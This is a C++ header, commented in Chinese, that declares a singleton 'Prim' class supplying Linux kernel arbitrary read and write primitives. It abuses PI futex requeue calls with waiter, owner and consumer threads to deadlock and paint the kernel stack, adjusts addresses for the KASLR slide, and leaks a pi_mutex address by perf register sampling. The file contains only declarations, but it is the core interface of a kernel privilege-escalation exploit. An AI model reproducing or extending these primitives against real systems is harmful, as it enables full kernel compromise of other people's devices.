#pragma once
#include <condition_variable>
#include <mutex>
#include <thread>
#include <vector>
//读写原语类
class Prim {
public:
    static Prim& getInstance() {
        static Prim instance;
        return instance;
    }
    Prim(const Prim&) = delete;
    Prim& operator=(const Prim&) = delete;
    Prim(Prim&&) = delete;
    Prim& operator=(Prim&&) = delete;
    //读写原语
    //调用者需确保 *addr 前8(layout=0)/8-16字节(layout=1)可写，否则崩溃
    void read_link(unsigned long addr, std::vector<unsigned long> &data, unsigned long n, int layout);
    // 读直映射地址（target 不加 slide）
    void read_link_direct(unsigned long addr, std::vector<unsigned long> &data, unsigned long n, int layout);
    //调用者需确保 *val 前8(layout=0)/8-16字节(layout=1)可写，否则崩溃
    void write_link(unsigned long addr, unsigned long val, int layout);
    // 只让 W 重新涂一次内核栈 fpsimd 块，不执行 consumer。
    void paint_custom();
    // addr 为链接地址（加 slide），val 已是最终内核地址（直映射），不再加 slide。
    void write_link_direct(unsigned long addr, unsigned long val, int layout);
    // 泄 pi_mutex 用：本线程阻塞在 f_chain2 的 rt_mutex_slowlock（x20=&pi_state->pi_mutex），
    // 外部 perf 采样其寄存器即可拿到真实 rt_mutex 地址。
    long lock_chain2_timeout(int ms);
private:
    //触发死锁和消费的3线程
    void waiter();
    void owner();
    void consumer();
    long w_tid = 0;
    std::thread w, o;
    int f_wait = 0, f_chain = 0, f_target = 0, f_chain2 = 0;//PI futex
    std::atomic<bool> w_owns_chain{}, o_owns_target{};

    std::mutex rw_mtx{};//读写原语必须是原子操作
    int delay_us = 0; // 涂完栈等多久消费
    unsigned long addr_last_read = 0, layout_last_read = -1; //上次读的地址和布局
    void check_addr(int layout);

    //涂栈和析构通知
    std::condition_variable cv{};
    std::atomic<bool> place_stack{}, cleanup{};
    std::mutex cv_mtx{};
    //无锁写原语，给read_p用
    void write_link_no_lock(unsigned long addr, unsigned long val, int layout);
    void write_link_no_lock_impl(unsigned long addr, unsigned long val, int layout, bool slide_val);
    //用户态接口的原始内存转储，n单位是8字节
    std::vector<unsigned long> get_api(unsigned long n);

    Prim();
    ~Prim();
    //系统调用
    long lock_pi(int *uaddr);
    long lock_pi_timeout(int *uaddr, int ms);
    long unlock_pi(int *uaddr);
    long wait_requeue_pi(int *uaddr, int *uaddr2);
    long cmp_requeue_pi(int *uaddr, int *uaddr2, int cmpval);
    long sched_setattr_batch(long tid);
};
